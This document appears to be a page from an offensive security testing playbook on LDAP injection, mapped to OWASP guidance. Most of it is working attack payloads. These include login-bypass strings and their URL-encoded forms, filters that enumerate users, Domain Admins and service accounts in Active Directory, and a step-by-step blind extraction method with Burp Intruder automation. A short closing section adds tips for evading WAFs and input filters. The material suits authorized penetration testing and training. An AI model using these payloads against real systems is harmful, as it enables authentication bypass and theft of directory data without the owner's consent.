# LDAP Injection

> **OWASP Mapping:** WSTG-INPV-06 — Testing for LDAP Injection
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-90
> **Detection Risk:** Medium
> **Impact Risk:** High

---

## Strategic Overview

LDAP injection targets applications that construct LDAP queries from user input without proper sanitization. LDAP (Lightweight Directory Access Protocol) is widely used in enterprise environments for authentication, authorization, and directory lookups, making LDAP injection a direct path to authentication bypass and sensitive directory data extraction.

Applications vulnerable to LDAP injection are commonly found in corporate intranets, single sign-on portals, employee directories, address book lookups, and any web application that authenticates against Active Directory or other LDAP-compatible directories.

The attack surface is smaller than SQL injection since fewer applications directly construct LDAP filters from user input, but when present, the impact is severe: complete authentication bypass, enumeration of all directory objects (users, groups, organizational units), and exposure of sensitive attributes (email, phone, manager hierarchy, group memberships).

## Technical Deep-Dive

### LDAP Filter Syntax Fundamentals

LDAP search filters use prefix notation enclosed in parentheses:

```
# Simple filter
(cn=John Smith)

# AND filter
(&(cn=John)(sn=Smith))

# OR filter
(|(cn=John)(cn=Jane))

# NOT filter
(!(cn=John))

# Wildcard
(cn=J*)

# Presence (attribute exists)
(cn=*)

# Common attributes
cn        = Common Name
sn        = Surname
uid       = User ID
mail      = Email
userPassword = Password (often restricted)
memberOf  = Group membership
objectClass = Object type
```

A typical vulnerable authentication query:

```
(&(uid=USER_INPUT)(userPassword=PASS_INPUT))
```

### Authentication Bypass

#### Simple Tautology

```
# Input for username field:
*)(uid=*))(|(uid=*

# Resulting filter:
(&(uid=*)(uid=*))(|(uid=*)(userPassword=anything))

# The first filter matches everything; remainder is ignored or parsed separately
```

#### Closing Parenthesis Injection

```
# Username: admin)(&)
# Password: anything

# Resulting filter:
(&(uid=admin)(&))(userPassword=anything))

# (&) is always TRUE in LDAP, so this authenticates as admin
# The trailing portion after the first complete filter is ignored
```

#### OR-Based Bypass

```
# Username: *)(|(objectClass=*
# Password: anything

# Resulting filter:
(&(uid=*)(|(objectClass=*)(userPassword=anything)))

# uid=* matches all users, OR clause always true
```

#### NULL Bind Exploitation

```
# Some LDAP servers allow binding with empty password
# Username: admin
# Password: (empty)

# If the application passes empty password directly to LDAP bind
# Many LDAP servers treat empty password as anonymous bind = success
```

#### Wildcard Authentication

```
# Username: *
# Password: *

# Resulting filter:
(&(uid=*)(userPassword=*))

# Matches any user with any password attribute present
```

### Practical Attack Payloads

#### Login Form Bypass Payloads

```
# Test each in username field (with any password):
*
*)(&
*)(uid=*))(|(uid=*
admin)(&)
admin)(|(password=*
*))%00
admin)(!(&(1=0
admin))(objectClass=*))(|(objectClass=*
```

#### URL-Encoded Variants

```
# For GET parameters or URL-encoded POST bodies
%2a                           # *
%2a%29%28%26                  # *)(&
%2a%29%28uid%3d%2a%29%29%28%7c%28uid%3d%2a   # *)(uid=*))(|(uid=*
admin%29%28%26%29             # admin)(&)
```

### Data Extraction via Search Filter Manipulation

When user input reaches a search filter (directory lookups, employee search):

#### Enumerate Users

```
# If search function uses: (cn=USER_INPUT*)
# Input: *
# Returns all entries

# Input: a*
# Returns entries starting with 'a'

# Input: admin*
# Returns entries matching admin*
```

#### Extract Specific Attributes

```
# Inject OR clause to find entries with specific attributes
# Input: *)(mail=*@admin*
# Filter becomes: (cn=*)(mail=*@admin*)
# Returns entries with admin email addresses

# Input: *)(memberOf=CN=Domain Admins*
# Filter: (cn=*)(memberOf=CN=Domain Admins*)
# Returns Domain Admin group members

# Input: *)(userPassword=*
# Filter: (cn=*)(userPassword=*)
# Attempts to access password attribute (usually restricted)
```

#### Enumerate Object Classes

```
# Input: *)(objectClass=computer
# Reveals computer objects in the directory

# Input: *)(objectClass=group
# Reveals group objects

# Input: *)(objectClass=organizationalUnit
# Reveals OU structure

# Input: *)(objectClass=person
# Reveals person objects
```

### Blind LDAP Injection

When the application does not return query results directly but shows a binary response (login success/failure, "user found"/"user not found"):

#### Boolean-Based Blind Extraction

```
# Determine if attribute value starts with specific character
# Testing password attribute character by character:

# Does admin's description start with 'a'?
admin)(description=a*
admin)(description=b*
admin)(description=c*
# ... continue until different response indicates match

# Then second character:
admin)(description=ca*
admin)(description=cb*

# Binary search approach for efficiency:
admin)(description>=m*     # Is first char >= 'm'?
admin)(description>=t*     # Is first char >= 't'?
# Narrow down range
```

#### Attribute Existence Testing

```
# Test if specific attributes exist on objects
admin)(telephoneNumber=*    # Does admin have phone number?
admin)(title=*              # Does admin have title?
admin)(department=*         # Does admin have department?
admin)(manager=*            # Does admin have manager set?
admin)(sshPublicKey=*       # Does admin have SSH key? (custom attr)
```

#### Extracting Attribute Names

```
# If you can test attribute existence, enumerate unknown attributes:
# Common LDAP attributes to test:
uid, cn, sn, givenName, mail, telephoneNumber,
title, department, manager, memberOf,
userPassword, userCertificate, sshPublicKey,
employeeNumber, employeeType, street, l, st,
postalCode, co, homeDirectory, loginShell,
description, info, physicalDeliveryOfficeName
```

### LDAP Injection in Different Contexts

#### Search Functionality

```
# Application: employee directory search
# Backend: (&(objectClass=person)(cn=USER_INPUT*))

# Payload to dump all users:
*)(objectClass=*

# Payload to find admins:
*)(memberOf=CN=Administrators,CN=Builtin,DC=corp,DC=local
```

#### Group Membership Checks

```
# Application checks: (&(uid=USER)(memberOf=CN=Allowed,DC=corp,DC=local))
# Inject to bypass group check:
admin)(|(memberOf=*
```

#### Password Change Functions

```
# Application: (&(uid=USER_INPUT)(userPassword=OLD_PASS))
# If vulnerable, bypass old password check:
admin)(&)(|(uid=*
```

### LDAP Injection in Active Directory

Active Directory uses LDAP as its query protocol, making AD-integrated web apps potential targets:

```
# Enumerate Domain Admins
*)(memberOf=CN=Domain Admins,CN=Users,DC=DOMAIN,DC=LOCAL)(&

# Find service accounts
*)(servicePrincipalName=*

# Find computers
*)(objectCategory=computer

# Find disabled accounts
*)(userAccountControl:1.2.840.113556.1.4.803:=2

# Find accounts with non-expiring passwords
*)(userAccountControl:1.2.840.113556.1.4.803:=65536

# Enumerate GPO links
*)(objectClass=groupPolicyContainer
```

### Burp Suite Integration

- **Repeater:** Manually test LDAP injection payloads, observe response differences
  - Monitor response length/content to differentiate true/false conditions
  - Test with and without URL encoding of special characters `(`, `)`, `*`, `\`, `|`, `&`
- **Intruder:** Automate blind extraction
  - Sniper mode with charset payload for character-by-character extraction
  - Grep Extract to identify boolean indicators in responses
- **Scanner:** Burp's active scanner includes basic LDAP injection checks
- **Logger++:** Filter for LDAP-related parameters across all requests

### Special Character Handling

LDAP specification requires escaping these characters:

```
*    -> \2a
(    -> \28
)    -> \29
\    -> \5c
NUL  -> \00
/    -> \2f
```

When testing, try both raw and escaped forms. Some applications escape some characters but miss others:

```
# If * is filtered, try \2a
# If ( is filtered, try \28
# NULL byte to truncate filter:
admin%00)(anything_here_ignored
admin\00
```

## Detection & Mitigation Awareness

**Detection indicators:**
- Application firewalls monitoring for LDAP metacharacters (`*`, `(`, `)`, `|`, `&`)
- LDAP server logs showing unusual search filters or high-volume queries
- Authentication logs capturing wildcard or tautology-based login attempts
- IDS rules matching known LDAP injection patterns

**Evasion considerations:**
- URL encoding of LDAP special characters bypasses many input filters
- NULL byte injection can truncate filters before closing parentheses
- Applications may validate some contexts (login) but not others (search)
- Double encoding may bypass WAF rules while being decoded by the application

## Cross-References

- [Brute Force and Credential Stuffing](../04-authentication-attacks/brute-force-and-credential-stuffing.md) — Authentication attack techniques that complement LDAP injection
- [SQL Injection](sql-injection.md) — Related injection techniques targeting different query languages

## References

- OWASP Testing Guide: WSTG-INPV-06 - Testing for LDAP Injection
- PayloadsAllTheThings: LDAP Injection
- HackTricks: LDAP Injection
- RFC 4515: LDAP String Representation of Search Filters
- BlackHat: LDAP Injection & Blind LDAP Injection
